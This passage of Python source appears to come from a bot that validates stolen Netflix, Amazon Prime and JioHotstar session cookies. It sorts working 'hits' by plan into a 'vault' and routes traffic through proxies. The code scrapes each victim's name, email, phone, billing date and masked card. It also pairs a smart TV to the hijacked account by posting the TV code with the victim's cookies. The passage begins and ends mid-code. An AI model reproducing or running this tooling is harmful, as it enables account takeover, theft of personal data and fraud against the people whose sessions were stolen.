        try: data = json.loads(data)
        except Exception: return []
    if isinstance(data, dict):
        if "cookies" in data and isinstance(data["cookies"], (list, dict)):
            return _json_to_cookie_list(data["cookies"])
        if "items" in data and isinstance(data["items"], (list, dict)):
            return _json_to_cookie_list(data["items"])
        out = []
        for k, v in data.items():
            if isinstance(v, str): out.append({"name": k, "value": v})
            elif isinstance(v, dict) and "value" in v:
                it = dict(v); it.setdefault("name", k); out.append(it)
        return out
    if isinstance(data, list):
        return [c for c in data if isinstance(c, dict) and c.get("name") and c.get("value") is not None]
    return []

def _netscape_lines(entries, default_domain=".example.com"):
    lines = ["# Netscape HTTP Cookie File"]
    for c in entries:
        n = c.get("name", ""); v = c.get("value", "")
        if not n: continue
        dom = c.get("domain") or default_domain
        pfx = "#HttpOnly_" if c.get("httpOnly") and not dom.startswith("#HttpOnly_") else ""
        try: exp = int(c.get("expirationDate") or c.get("expires") or 0)
        except Exception: exp = 0
        path = c.get("path") or "/"; sec = "TRUE" if c.get("secure") else "FALSE"
        lines.append(f"{pfx}{dom}\tTRUE\t{path}\t{sec}\t{exp}\t{n}\t{v}")
    return "\n".join(lines)


def convert_to_pure_netscape(raw: str, domain: str = ".netflix.com") -> str:
    if not raw: return ""
    s = raw.strip()
    if s[:1] in ("{", "["):
        try:
            e = _json_to_cookie_list(json.loads(s))
            if e: return _netscape_lines(e, default_domain=domain)
        except Exception: pass
    lines = ["# Netscape HTTP Cookie File"]
    has_netscape = False
    for line in s.splitlines():
        line = line.strip()
        if not line or (line.startswith("#") and not line.startswith("#HttpOnly_")):
            continue
        p = line.split("\t")
        if len(p) >= 7 and p[5].strip():
            lines.append(line)
            has_netscape = True
    if has_netscape: return "\n".join(lines)
    if "=" in s and "\t" not in s:
        for part in s.split(";"):
            part = part.strip()
            if "=" in part:
                k, _, v = part.partition("=")
                k = k.strip(); v = v.strip()
                if k:
                    lines.append(f"{domain}\tTRUE\t/\tFALSE\t0\t{k}\t{v}")
        if len(lines) > 1: return "\n".join(lines)
    return s


def normalize_to_netscape(raw_input: str) -> str:
    if not raw_input: return ""
    s = raw_input.strip()
    if s[:1] in ("{", "["):
        try:
            e = _json_to_cookie_list(json.loads(s))
            if e: return _netscape_lines(e, default_domain=".amazon.com")
        except Exception: pass
    if "=" in s and "\t" not in s:
        return "# Netscape HTTP Cookie File\n" + "\n".join(
            f".amazon.com\tTRUE\t/\tFALSE\t0\t{p.split('=',1)[0].strip()}\t{p.split('=',1)[1].strip()}"
            for p in s.split(";") if "=" in p)
    lines = ["# Netscape HTTP Cookie File"]
    for line in s.splitlines():
        line = line.strip()
        if not line or (line.startswith("#") and not line.startswith("#HttpOnly_")): continue
        p = line.split("\t")
        if len(p) >= 7 and p[5].strip(): lines.append(line)
    return "\n".join(lines) if len(lines) > 1 else s

def parse_netscape_cookies(raw: str) -> dict:
    ck = {}
    for line in (raw or "").splitlines():
        line = line.strip()
        if not line or (line.startswith("#") and not line.startswith("#HttpOnly_")): continue
        p = line.split("\t")
        if len(p) >= 7 and p[5].strip():
            ck[p[5].strip()] = "\t".join(p[6:]).strip().strip('"')
    return ck

def build_amazon_cookie_header(ck):
    pairs = []
    for k, v in ck.items():
        ak = re.sub(r"-main-av$", "-main", k)
        pairs.extend([f"{ak}={v}"] + ([f"{k}={v}"] if ak != k else []))
    return "; ".join(pairs)

def build_prime_cookie_header(ck):
    return "; ".join(f"{k}={v}" for k, v in ck.items())

# v7.8: load_cookie_file — strips Serzex footer for Prime cookies
def load_cookie_file(path):
    raw = open(path, "r", encoding="utf-8", errors="ignore").read()
    # v7.8: strip @Serzex_demon footer if present
    raw = _clean_prime_cookie(raw)
    norm = normalize_to_netscape(raw)
    return parse_netscape_cookies(norm), norm

def has_session(jar): return any(k in jar for k in SESSION_KEYS)


# ===========================================================================
# AMZN flows
# ===========================================================================
def validate_session(ck, proxy=None):
    if not any(k in ck for k in ("at-main", "at-main-av", "session-token")):
        return {"valid": False, "expired": True, "error": "Missing auth"}
    try:
        r = _do_http("GET", AMZ_CBL_URL,
                     headers={**DEF_HDRS, "Cookie": build_amazon_cookie_header(ck)},
                     allow_redirects=False, timeout=TIMEOUT_VALID, proxy=proxy)
    except Exception as e:
        return {"valid": False, "expired": False, "error": str(e)}
    if r.status_code == 200 and ("cbl-input-code-form" in r.text or "cbl-registration-field" in r.text):
        return {"valid": True, "expired": False}
    if r.status_code in (301, 302, 307) and "signin" in r.headers.get("Location", ""):
        return {"valid": False, "expired": True, "error": "Expired"}
    return {"valid": False, "expired": False, "error": f"HTTP {r.status_code}"}

def _det_cache_get(key):
    with _DET_CACHE_LOCK:
        try: idx = list(_DET_CACHE_KEYS).index(key)
        except ValueError: return None
        return _DET_CACHE[idx][1]

def _det_cache_put(key, value):
    with _DET_CACHE_LOCK:
        _DET_CACHE_KEYS.append(key)
        _DET_CACHE.append((key, value))

def fetch_subscription_details(ck, proxy=None):
    key = hash(frozenset(ck.items()))
    cached = _det_cache_get(key)
    if cached is not None: return cached
    lc = ck.get("lc-main-av") or ck.get("lc-main") or "en_US"
    info = {"valid": False, "plan": "Prime Video",
            "country": lc.split("_")[-1].upper() if "_" in lc else "US",
            "account_name": None, "is_subscribed": False,
            "subscription_id": None, "payment_method": None, "profiles": None}
    try:
        hdrs = {**DEF_HDRS, "Cookie": build_prime_cookie_header(ck)}
        r = _do_http("GET", "https://www.primevideo.com/settings/your-account",
                     headers=hdrs, allow_redirects=False,
                     timeout=TIMEOUT_VALID, proxy=proxy)
        if r.status_code in (301, 302, 303, 307, 308) and "/region/" in r.headers.get("Location", ""):
            loc = r.headers["Location"]
            r = _do_http("GET", loc if loc.startswith("http") else f"https://www.primevideo.com{loc}",
                         headers=hdrs, allow_redirects=True, timeout=TIMEOUT_VALID, proxy=proxy)
        if r.status_code == 200:
            t = r.text; info["valid"] = True
            c_m = re.search(r'"recordTerritory":\s*"([^"]+)"', t)
            p_m = re.search(r'"header":\s*\{\s*"title":\s*\{[^}]*"string":\s*"([^"]+)"', t)
            s_m = re.search(r'subscriptionId=([A-Z0-9]+)', t)
            if c_m: info["country"] = c_m.group(1).upper()
            if s_m: info["subscription_id"] = s_m.group(1)
            info["plan"] = p_m.group(1) if p_m else ("Amazon Prime" if "Amazon Prime" in t else "Prime Video")
            card_m = re.search(r'"paymentMethodNumber":\s*\{\s*"prefix":\s*"([^"]*)",\s*"lastDigits":\s*"([^"]*)"\s*\}', t)
            hdr_m = re.search(r'"paymentMethodHeader":\s*"([^"]+)"', t)
            if card_m:
                info["payment_method"] = f"{hdr_m.group(1) if hdr_m else 'Card'} - {card_m.group(2)}"
            profs = re.findall(r'"profileName":\s*"([^"]+)"', t)
            if profs: info["profiles"] = ", ".join(dict.fromkeys(profs))
            nm = re.search(r'"customerName":\s*"([^"]+)"', t)
            if nm: info["account_name"] = nm.group(1).strip()
            info["is_subscribed"] = bool(info["subscription_id"] or info["payment_method"])
        else:
            info["valid"] = True
    except Exception: pass
    _det_cache_put(key, info)
    return info

def pair_smart_tv(ck, tv_code, proxy=None):
    code = re.sub(r"[^A-Za-z0-9]", "", tv_code or "").upper().strip()
    if len(code) != 6: return {"success": False, "error": "Invalid code format"}
    s = Session()
    ck_hdr = build_amazon_cookie_header(ck)
    hdrs = {**DEF_HDRS, "Cookie": ck_hdr}
    try:
        r = s.get(AMZ_CBL_URL, headers=hdrs, proxies=proxy, allow_redirects=False, timeout=TIMEOUT_ACT)
    except Exception as e:
        return {"success": False, "error": f"reach: {e}"}
    if r.status_code != 200: return {"success": False, "error": f"HTTP {r.status_code}"}
    csrf = re.search(r"name=['\"]csrfToken['\"][^>]*value=['\"]([^'\"]+)['\"]", r.text, re.I)
    if not csrf: return {"success": False, "error": "CSRF"}
    lang = re.search(r"name=['\"]language['\"][^>]*value=['\"]([^'\"]+)['\"]", r.text, re.I)
    for k, v in s.get_dict().items(): ck_hdr += f"; {k}={v}"
    ph = {**hdrs, "Cookie": ck_hdr, "Content-Type": "application/x-www-form-urlencoded",
          "Origin": "https://www.amazon.com", "Referer": AMZ_CBL_URL}
    try:
        pr = s.post(AMZ_CBL_URL,
                    data={"csrfToken": csrf.group(1), "cbl-code": code,
                          "language": lang.group(1) if lang else "en_US"},
                    headers=ph, proxies=proxy, allow_redirects=False, timeout=TIMEOUT_ACT)
    except Exception as e:
        return {"success": False, "error": f"POST: {e}"}
    loc = pr.headers.get("Location", "")
    st = urllib.parse.parse_qs(urllib.parse.urlparse(loc).query).get("cbl-status", [""])[0]
    if any(k in loc or k in st for k in ("success", "successfully_authorized")):
        return {"success": True, "device": "Smart TV"}
    if "/a/code/info" in loc:
        try:
            iu = loc if loc.startswith("http") else f"https://www.amazon.com{loc}"
            ir = s.get(iu, headers=hdrs, proxies=proxy, allow_redirects=True, timeout=TIMEOUT_ACT)
            dev = re.search(r'<div class="a-column a-span9 a-span-last">\s*([^<]+)\s*</div>', ir.text, re.I)
            ac = (re.search(r'name=[\'"]csrfToken[\'"]\s+value=[\'"]([^\'"]+)[\'"]', ir.text, re.I) or csrf).group(1)
            ar = s.post("https://www.amazon.com/a/code/info/approve",
                        data={"cbl-code": code, "csrfToken": ac},
                        headers={**ph, "Referer": iu}, proxies=proxy,
                        allow_redirects=False, timeout=TIMEOUT_ACT)
            aloc = ar.headers.get("Location", "")
            ast = urllib.parse.parse_qs(urllib.parse.urlparse(aloc).query).get("cbl-status", [""])[0]
            if any(k in aloc or k in ast for k in ("success", "successfully_authorized")) or ar.status_code == 200:
                return {"success": True, "device": dev.group(1).strip() if dev else "Smart TV"}
            return {"success": False, "error": f"Rejected: {ast or aloc}"}
        except Exception as e:
            return {"success": False, "error": f"approve: {e}"}
    if "invalid_code" in st or "invalid_code" in loc:
        return {"success": False, "error": "Invalid or expired TV code"}
    return {"success": False, "error": "Unknown"}


# ===========================================================================
# Netflix flows
# ===========================================================================
def nf_canonicalize(n): return NF_CANONICAL.get(str(n or "").strip().lower(), str(n or "").strip())
def nf_is_cookie(d, n): return nf_canonicalize(n) in NF_ALL_NAMES or "netflix." in str(d or "").lower()

def _nf_decode_value(value):
    if value is None: return None
    cleaned = html_mod.unescape(str(value))
    cleaned = cleaned.replace("\\/", "/").replace('\\"', '"').replace("\\n", " ")
    for _ in range(2):
        prev = cleaned
        cleaned = re.sub(r"\\u([0-9a-fA-F]{4})", lambda m: chr(int(m.group(1), 16)), cleaned)
        cleaned = re.sub(r"\\x([0-9a-fA-F]{2})", lambda m: chr(int(m.group(1), 16)), cleaned)
        if cleaned == prev: break
    cleaned = re.sub(r"\s+", " ", cleaned).strip()
    return cleaned or None

def nf_extract_netscape(raw):
    out = []
    for line in raw.splitlines():
        if line.startswith("#HttpOnly_"): line = line[len("#HttpOnly_"):]
        p = line.split("\t")
        if len(p) < 7: p = re.split(r"\s+", line, maxsplit=6)
        if len(p) < 7: continue
        if p[1].upper() not in ("TRUE", "FALSE"): continue
        if p[3].upper() not in ("TRUE", "FALSE"): continue
        if not re.match(r"^-?\d+(?:\.\d+)?$", p[4].strip()): continue
        n = nf_canonicalize(p[5])
        if not nf_is_cookie(p[0], n): continue
        out.append({"name": n, "value": p[6]})
    return out

def nf_extract_json(raw):
    try: data = json.loads(raw)
    except Exception: return []
    out = []
    for c in _json_to_cookie_list(data):
        n = nf_canonicalize(c.get("name", ""))
        if not nf_is_cookie(c.get("domain", ""), n): continue
        out.append({"name": n, "value": c.get("value", "")})
    return out

def nf_extract_raw(raw):
    pat = re.compile(
        r"(?:['\"])?(?P<name>" + "|".join(sorted(NF_ALL_NAMES, key=len, reverse=True)) +
        r")(?:['\"])?\s*(?:=|:)\s*(?P<value>\"[^\"]*\"|'[^']*'|[^;\s]+)", re.I)
    out = []
    for m in pat.finditer(raw):
        n = nf_canonicalize(m.group("name")); v = m.group("value")
        if len(v) >= 2 and v[0] == v[-1] and v[0] in {"'", '"'}: v = v[1:-1]
        else: v = v.rstrip(",")
        out.append({"name": n, "value": v})
    return out

def nf_extract_dict(raw):
    for ex in (nf_extract_json, nf_extract_netscape, nf_extract_raw):
        e = ex(raw)
        if e: break
    else: return None
    ck = {}
    for x in e:
        if x["name"] not in ck: ck[x["name"]] = x["value"]
    return ck if "NetflixId" in ck else None


def nf_get_nftoken(cookies, timeout=5):
    if not cookies.get("NetflixId"): return None
    hdrs = dict(NFTOKEN_HEADERS)
    hdrs["Cookie"] = f"NetflixId={cookies['NetflixId']}"
    url = NF_TOKEN_URL + "?" + urllib.parse.urlencode(NFTOKEN_PARAMS)
    try:
        r = _do_http("GET", url, headers=hdrs, timeout=timeout)
        if r.status_code == 200:
            data = r.json()
            tok = (
                ((data.get("value") or {}).get("account") or {}).get("token") or {}
            ).get("default") or {}
            token = _nf_decode_value(tok.get("token"))
            expires_raw = tok.get("expires")
            expires = expires_raw  # raw epoch-ms (e.g. 1795832741797)
            # v8.0: convert ms-epoch to human-readable datetime string
            if token and expires is not None:
                try:
                    if isinstance(expires_raw, (int, float)) and expires_raw > 1_000_000_000_000:
                        expires_dt = datetime.fromtimestamp(expires_raw / 1000.0, tz=timezone.utc)
                        expires = expires_dt.strftime("%Y-%m-%d %H:%M:%S UTC")
                    elif isinstance(expires_raw, str) and expires_raw.isdigit():
                        ev = int(expires_raw)
                        if ev > 1_000_000_000_000:
                            expires_dt = datetime.fromtimestamp(ev / 1000.0, tz=timezone.utc)
                            expires = expires_dt.strftime("%Y-%m-%d %H:%M:%S UTC")
                except Exception:
                    pass
            if token:
                return {"token": token, "expires": expires}
    except Exception:
        pass
    return None


def nf_parse_graphql_info(payload_text):
    try: payload = json.loads(payload_text)
    except Exception: return {}
    if not isinstance(payload, dict): return {}
    data = payload.get("data")
    if not isinstance(data, dict): return {}
    ga = data.get("growthAccount") or {}
    cp = data.get("currentProfile") or {}
    cur_plan = ((ga.get("currentPlan") or {}).get("plan") or {})
    nxt_plan = ((ga.get("nextPlan") or {}).get("plan") or {})
    nxt_billing = ga.get("nextBillingDate") or {}
    hold_meta = ga.get("growthHoldMetadata") or {}
    pay_methods = ga.get("growthPaymentMethods") or []
    pay = pay_methods[0] if pay_methods and isinstance(pay_methods[0], dict) else {}
    pay_logo = (pay.get("paymentOptionLogo") or {}).get("paymentOptionLogo")
    pay_typename = str(pay.get("__typename") or "")
    pay_text = _nf_decode_value(pay.get("displayText"))
    profiles = ga.get("profiles") or []

    email_value = None; email_verified = None
    gemail = cp.get("growthEmail") or {}
    eobj = gemail.get("email") or {}
    email_value = eobj.get("value") if isinstance(eobj, dict) else None
    email_verified = gemail.get("isVerified")
    if not email_value:
        for pr in profiles:
            ge = (pr or {}).get("growthEmail") or {}
            eo = ge.get("email") or {}
            ev = eo.get("value") if isinstance(eo, dict) else None
            if ev:
                email_value = ev; email_verified = ge.get("isVerified"); break

    profile_names = []
    for pr in profiles:
        if isinstance(pr, dict):
            nm = _nf_decode_value(pr.get("name"))
            if nm and nm not in profile_names: profile_names.append(nm)

    feature_types = []
    for plan_obj in (cur_plan, nxt_plan):
        for f in (plan_obj.get("availableFeatures") or []):
            if isinstance(f, dict) and f.get("type"):
                feature_types.append(str(f["type"]).upper())

    def _price(plan_obj):
        if not isinstance(plan_obj, dict): return None
        for k in ("priceDisplay", "displayPrice", "formattedPrice", "formattedPlanPrice"):
            v = _nf_decode_value(plan_obj.get(k))
            if v: return v
        po = plan_obj.get("price")
        if isinstance(po, dict):
            for k in ("displayValue", "formatted", "value"):
                v = _nf_decode_value(po.get(k))
                if v: return v
        return None

    hold_status = None
    for cand in (hold_meta.get("isUserOnHold"), hold_meta.get("holdStatus"),
                 hold_meta.get("isOnHold"), ga.get("isUserOnHold"),
                 ga.get("holdStatus"), ga.get("isOnHold")):
        if cand is True: hold_status = "Yes"; break
        if cand is False: hold_status = "No"; break

    info = {
        "accountOwnerName": _nf_decode_value(cp.get("name")),
        "email": _nf_decode_value(email_value),
        "countryOfSignup": _nf_decode_value(((ga.get("countryOfSignUp") or {}).get("code"))),
        "memberSince": _nf_decode_value(ga.get("memberSince")),
        "nextBillingDate": _nf_decode_value(nxt_billing.get("localDate") or nxt_billing.get("date")),
        "userGuid": _nf_decode_value(ga.get("ownerGuid") or cp.get("guid")),
        "showExtraMemberSection": "Yes" if "EXTRA_MEMBER" in feature_types else ("No" if feature_types else None),
        "membershipStatus": _nf_decode_value(ga.get("membershipStatus")),
        "localizedPlanName": _nf_decode_value(cur_plan.get("name") or nxt_plan.get("name")),
        "planPrice": _price(cur_plan) or _price(nxt_plan),
        "paymentMethodType": _nf_decode_value(pay_logo or ga.get("payer")),
        "maskedCard": None,
        "videoQuality": _nf_decode_value(cur_plan.get("videoQuality")),
        "maxStreams": _nf_decode_value(cur_plan.get("maxStreams")),
        "holdStatus": hold_status,
        "emailVerified": "Yes" if email_verified else ("No" if email_verified is False else None),
        "profiles": ", ".join(profile_names) if profile_names else None,
    }

    if "Card" in pay_typename:
        info["paymentMethodType"] = "CC"
        if pay_text:
            info["maskedCard"] = pay_text if re.fullmatch(r"\d{4}", pay_text) else pay_text

    return {k: v for k, v in info.items() if v not in (None, "", [], {})}


def _normalize_plan_key(name):
    if not name: return "unknown"
    s = unicodedata.normalize("NFKD", str(name))
    s = "".join(c for c in s if not unicodedata.combining(c))
    s = re.sub(r"[^\w]+", "_", s.lower()).strip("_")
    return s or "unknown"

def nf_derive_plan(info, is_subscribed):
    raw_plan = _nf_decode_value(info.get("localizedPlanName"))
    raw_quality = _nf_decode_value(info.get("videoQuality"))
    streams_str = _nf_decode_value(info.get("maxStreams"))
    try: streams = int(re.search(r"\d+", streams_str).group(0)) if streams_str else None
    except Exception: streams = None

    if not is_subscribed and not raw_plan:
        return "free", "Free"

    norm = _normalize_plan_key(raw_plan)
    aliases = {
        "premium": {"premium","cao_cap","caocap"," cao_c_ap","ozel","premium_plan","高級","高级","premium_extra_member"},
        "standard_with_ads": {"standard_with_ads","standardwithads","estandar_con_anuncios","padrao_com_anuncios","standard_with_adverts"},
        "standard": {"standard","estandar","padrao","standart","standar","standardowy","스탠다드","標準","standard","norma"},
        "basic": {"basic","basico","dasar","basique","basis","ベーシック","基本","temel","temel_paket"},
        "mobile": {"mobile","ponsel","movil","seluler","모바일","モバイル","มือถือ"},
    }
    for canon, alias_set in aliases.items():
        if norm in alias_set:
            label = canon.replace("_", " ").title()
            return canon, label
    if streams is not None:
        qnorm = _normalize_plan_key(raw_quality) if raw_quality else ""
        if streams >= 4 or qnorm in {"uhd","ultra_hd","4k"}: return "premium", "Premium"
        if streams >= 2 or qnorm in {"hd","full_hd"}: return "standard", "Standard"
        if streams == 1:
            if norm in {"ponsel","mobile"}: return "mobile", "Mobile"
            return "basic", "Basic"
    if raw_plan: return norm, raw_plan
    if not is_subscribed: return "free", "Free"
    return "unknown", "Unknown"


def nf_is_subscribed(info):
    status = _normalize_plan_key(info.get("membershipStatus"))
    if status == "current_member": return True
    plan = _nf_decode_value(info.get("localizedPlanName")) or ""
    mstatus = _nf_decode_value(info.get("membershipStatus")) or ""
    markers = ("extra member","miembro extra","membro extra","abonné supplémentaire","abbonato extra","ekstra uye","추가 회원","额外成员")
    for v in (plan, mstatus):
        if v and any(m in v.lower() for m in markers): return True
    return False

def nf_is_on_hold(info):
    hold = info.get("holdStatus")
    if hold == "Yes": return True
    if hold == "No": return False
    status = _normalize_plan_key(info.get("membershipStatus"))
    return any(t in status for t in ("hold","past_due","payment_retry","paused","suspend"))


def nf_check_account(cookies, timeout=TIMEOUT_VALID):
    if not cookies.get("NetflixId"): return None
    s = Session(cookies)
    try:
        r = s.get(NF_MEMBERSHIP_URL, headers=NF_HDRS, timeout=timeout, allow_redirects=True)
        if r.status_code != 200: return None
        if "/login" in r.url.lower() or "clearcookies" in r.url.lower(): return None
        info = nf_parse_graphql_info(r.text)
        if not info.get("countryOfSignup"):
            m = re.search(r'"currentCountry"\s*:\s*"([^"]+)"', r.text) or \
                re.search(r'"countryOfSignup":\s*"([^"]+)"', r.text)
            if m: info["countryOfSignup"] = m.group(1)
        if not info.get("localizedPlanName"):
            pm = re.search(r'"localizedPlanName"\s*:\s*"([^"]+)"', r.text) or \
                 re.search(r'"planName"\s*:\s*"([^"]+)"', r.text)
            if pm: info["localizedPlanName"] = pm.group(1)
        if not info.get("email"):
            em = re.search(r'"emailAddress"\s*:\s*"([^"]+)"', r.text)
            if em: info["email"] = em.group(1)
        if not info.get("accountOwnerName"):
            nm = re.search(r'"firstName"\s*:\s*"([^"]+)"', r.text) or \
                 re.search(r'"name"\s*:\s*"([^"]+)"', r.text)
            if nm: info["accountOwnerName"] = nm.group(1)
        if not info.get("countryOfSignup"): return None

        is_sub = nf_is_subscribed(info)
        plan_key, plan_label = nf_derive_plan(info, is_sub)
        has_tok = bool(nf_get_nftoken(cookies, timeout=4))

        return {
            "country": info.get("countryOfSignup") or "??",
            "plan": plan_label,
            "plan_key": plan_key,
            "email": info.get("email"),
            "name": info.get("accountOwnerName"),
            "member_since": info.get("memberSince"),
            "next_billing": info.get("nextBillingDate"),
            "payment_method": info.get("paymentMethodType"),
            "masked_card": info.get("maskedCard"),
            "video_quality": info.get("videoQuality"),
            "max_streams": info.get("maxStreams"),
            "plan_price": info.get("planPrice"),
            "hold_status": info.get("holdStatus"),
            "email_verified": info.get("emailVerified"),
            "profiles": info.get("profiles"),
            "user_guid": info.get("userGuid"),
            "is_subscribed": is_sub,
            "is_on_hold": nf_is_on_hold(info),
            "has_token": has_tok,
        }
    except Exception:
        return None


def _nf_unescape(t):
    return (t.replace(r"\x2B", "+").replace(r"\x2F", "/")
             .replace(r"\x3D", "=").replace(r"\/", "/"))

def _nf_find_any(html_text, *names):
    hits = []
    for n in names:
        for pat_str in (rf'"{n}"\s*:\s*"([^"]+)"', rf'\\"{n}\\"\s*:\s*\\"([^"\\]+)\\"'):
            try:
                for m in re.finditer(pat_str, html_text):
                    hits.append((n, m.group(1), m.start()))
            except Exception: pass
    hits.sort(key=lambda x: x[2])
    return hits


def nf_activate_tv2(session, code, timeout=TIMEOUT_ACT):
    try:
        r = session.get(NF_TV2_URL, headers={
            "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "sec-fetch-dest": "document", "sec-fetch-mode": "navigate",
            "sec-fetch-site": "none", "sec-fetch-user": "?1",
            "upgrade-insecure-requests": "1",
        }, timeout=timeout, allow_redirects=True)
    except Exception as e:
        return {"success": False, "error": f"tv2 fetch: {e}"}
    if r.status_code != 200:
        return {"success": False, "error": f"tv2 HTTP {r.status_code}"}

    updates = _nf_find_any(r.text, "requestScreenUpdate_serverScreenUpdate", "serverScreenUpdate")
    states  = _nf_find_any(r.text, "serverState")
    if not updates or not states:
        return {"success": False, "error": "token extraction failed"}

    u_name, u_val, u_pos = updates[0]
    s_name, s_val, s_pos = min(states, key=lambda x: abs(x[2] - u_pos))
    server_screen_update = _nf_unescape(u_val)
    server_state = _nf_unescape(s_val)
    referer = f"https://www.netflix.com/tv2?serverState={server_state}"

    payload = {
        "operationName": "CLCSScreenUpdate",
        "variables": {
            "format": "HTML", "imageFormat": "PNG", "locale": "en-EG",
            "serverScreenUpdate": server_screen_update,
            "serverState": server_state,
            "inputFields": [{"name": "rendezvousCode", "value": {"stringValue": code}}],
        },
        "extensions": {"persistedQuery": {"id": "62465a62-45fa-4b41-ab09-8e377c3e4f01", "version": 102}},
    }
    gql_h = {
        "accept": "*/*", "content-type": "application/json",
        "origin": "https://www.netflix.com", "referer": referer,
        "x-netflix.context.app-version": "vdb1dbfa6",
        "x-netflix.context.form-factor": "phone",
        "x-netflix.context.from-app": "false",
        "x-netflix.context.hawkins-version": "5.32.0",
        "x-netflix.context.is-android-stub-app": "false",
        "x-netflix.context.is-android-webview": "false",
        "x-netflix.context.is-consumption-only": "false",
        "x-netflix.context.is-inapp-browser": "false",
        "x-netflix.context.is-ios-webview": "false",
        "x-netflix.context.locales": "en-eg",
        "x-netflix.context.operation-name": "CLCSScreenUpdate",
        "x-netflix.context.ui-flavor": "akira",
        "x-netflix.request.attempt": "1",
        "x-netflix.request.clcs.bucket": "high",
        "x-netflix.request.client.context": json.dumps(
            {"appView": "rendezvousCodeEntry", "action": "Submitted", "appstate": "foreground"}),
        "x-netflix.request.id": _uuid.uuid4().hex,
        "x-netflix.request.originating.url": referer,
        "x-netflix.request.toplevel.uuid": str(_uuid.uuid4()),
    }
    try:
        r = session.post(NF_GRAPHQL_URL, headers=gql_h, data=json.dumps(payload), timeout=timeout)
    except Exception as e:
        return {"success": False, "error": f"graphql: {e}"}

    try: body = r.json()
    except Exception: body = {}
    result = (body.get("data") or {}).get("result") or {}
    screen = result.get("screen") or {}
    typename = (result.get("__typename") or "").lower()
    view = (screen.get("loggingViewName") or "").lower()

    if "approved" in view or "success" in view or "screenupdateeffect" in typename:
        return {"success": True, "view": view or typename}
    if view == "rendezvouscodeentry":
        return {"success": False, "error": "Invalid or expired TV code"}
    return {
        "success": True,
        "view": view or typename or "unknown",
        "note": f"auth ok — netflix wants user action on TV: {view or typename}",
    }


def nf_list_staging_files():
    if not NFLX_DIR.exists(): return []
    try:
        return [f for f in NFLX_DIR.iterdir() if f.is_file() and f.suffix.lower() in (".txt", ".json")]
    except Exception: return []

# v7.8: _hits_files reads from Prime Cookies Hit/ and Netflix Cookies Hit/
# v8.1: skips 'Netflix Cookies Hit/Free/' subdir (Free plan removed from vault)
def _hits_files(service: str) -> list:
    if service == "amzn": base = HITS_AMZN  # "Prime Cookies Hit/"
    elif service == "nflx": base = HITS_NFLX  # "Netflix Cookies Hit/"
    elif service == "jhs": base = HITS_JHS
    else: return []
    if not base.exists(): return []
    out = []
    try:
        for f in base.iterdir():
            if f.is_file() and not f.name.startswith("_") and f.suffix.lower() in (".txt", ".json"):
                out.append(f)
        if service == "nflx":
            for plan_key, plan_dir in NFLX_PLAN_DIRS.items():
                # v8.1: skip Free subdir completely (Free plan removed from vault)
                if plan_key == "free": continue
                if plan_dir.exists():
                    for f in plan_dir.iterdir():
                        if f.is_file() and f.suffix.lower() in (".txt", ".json"):
                            out.append(f)
    except Exception: pass
    return out

def _hits_files_by_plan(plan_key: str) -> list:
    plan_dir = NFLX_PLAN_DIRS.get(plan_key)
    if not plan_dir or not plan_dir.exists(): return []
    try:
        return [f for f in plan_dir.iterdir()
                if f.is_file() and f.suffix.lower() in (".txt", ".json")]
    except Exception:
        return []

def nf_hits_count(): return len(_hits_files("nflx"))
def amzn_hits_count(): return len(_hits_files("amzn"))
def jhs_hits_count(): return len(_hits_files("jhs"))
def nf_hits_count_by_plan(plan_key: str) -> int:
    return len(_hits_files_by_plan(plan_key))


def _nf_load_and_validate(f: Path):
    try:
        raw = f.read_text(encoding="utf-8", errors="ignore")
        ck = nf_extract_dict(raw)
        if not ck: return None
        info = nf_check_account(ck)
        if not info: return None
        info["_cookies"] = ck
        info["_raw"] = raw
        info["_path"] = f
        return info
    except Exception:
        return None


# ===========================================================================
# QR scanner
# ===========================================================================
def jhs_scan_qr_local(image_bytes: bytes):
    if not _HAS_PYZBAR: return None
    try:
        img = Image.open(io.BytesIO(image_bytes))
        results = _pyzbar_decode(img)
        if results:
            data = results[0].data
            if isinstance(data, bytes): return data.decode("utf-8", errors="replace")
            return str(data)
    except Exception as e:
        log.debug(f"pyzbar scan: {e}")
    return None

def jhs_scan_qr(image_bytes: bytes):
    decoded = jhs_scan_qr_local(image_bytes)
    if decoded: return decoded
    boundary = f"----axiom{_uuid.uuid4().hex}"
    body = (
        f"--{boundary}\r\n".encode()
        + b'Content-Disposition: form-data; name="file"; filename="qr_image.jpg"\r\n'
        + b"Content-Type: image/jpeg\r\n\r\n"
        + image_bytes + b"\r\n"
        + f"--{boundary}--\r\n".encode()
    )
    headers = {"Content-Type": f"multipart/form-data; boundary={boundary}"}
    proxy = _jhs_get_next_proxy()
    try:
        r = _do_http("POST", JHS_QR_SCAN_URL, headers=headers, data=body, timeout=20, proxy=proxy)
        if r.status_code == 200:
            data = r.json()
            if data and isinstance(data, list) and data[0].get("symbol") and \
               data[0]["symbol"][0].get("data"):
                return data[0]["symbol"][0]["data"]
    except Exception as e:
        log.warning(f"qr scan (api fallback): {e}")
    return None


# ===========================================================================
# JioHotstar flows
# ===========================================================================
def jhs_extract_dict(raw: str):
    ck = {}
    for line in raw.splitlines():
        line = line.strip()
        if not line: continue
        if line.startswith("#") and not line.startswith("#HttpOnly_"): continue
        if line.startswith("#HttpOnly_"): line = line[len("#HttpOnly_"):]
        p = line.split("\t")
        if len(p) >= 7 and p[5].strip():
            ck[p[5].strip()] = "\t".join(p[6:]).strip().strip('"')
    if not (ck.get("sessionUserUP") or ck.get("userUP")): return None
    return ck

def jhs_decode_jwt(token: str):
    try:
        parts = token.split(".")
        if len(parts) < 2: return None
        payload = parts[1]
        payload += "=" * (-len(payload) % 4)
        decoded = base64.urlsafe_b64decode(payload)
        return json.loads(decoded)
    except Exception:
        return None

def jhs_check_account(cookies: dict, timeout: int = JHS_PROXY_TIMEOUT):
    session_token = cookies.get("sessionUserUP") or cookies.get("userUP")
    device_id = cookies.get("deviceId")
    cookie_str = "; ".join(f"{k}={v}" for k, v in cookies.items())
    name = "Unknown"; phone = "Unknown"; jwt_plan = "Unknown"; jwt_expiry = "Unknown"
    if session_token:
        jwt_data = jhs_decode_jwt(session_token)
        if jwt_data and "sub" in jwt_data:
            try:
                sub_data = json.loads(jwt_data["sub"])
                name = sub_data.get("name", "Unknown")
                phone = sub_data.get("phone", "Unknown")
                if "subscriptions" in sub_data:
                    for country, plans in sub_data["subscriptions"].items():
                        for plan, details in plans.items():
                            jwt_plan = plan
                            jwt_expiry = (details.get("expiry", "Unknown") or "Unknown")[:10]
            except Exception: pass
    headers = {
        "accept": "application/json, text/plain, */*",
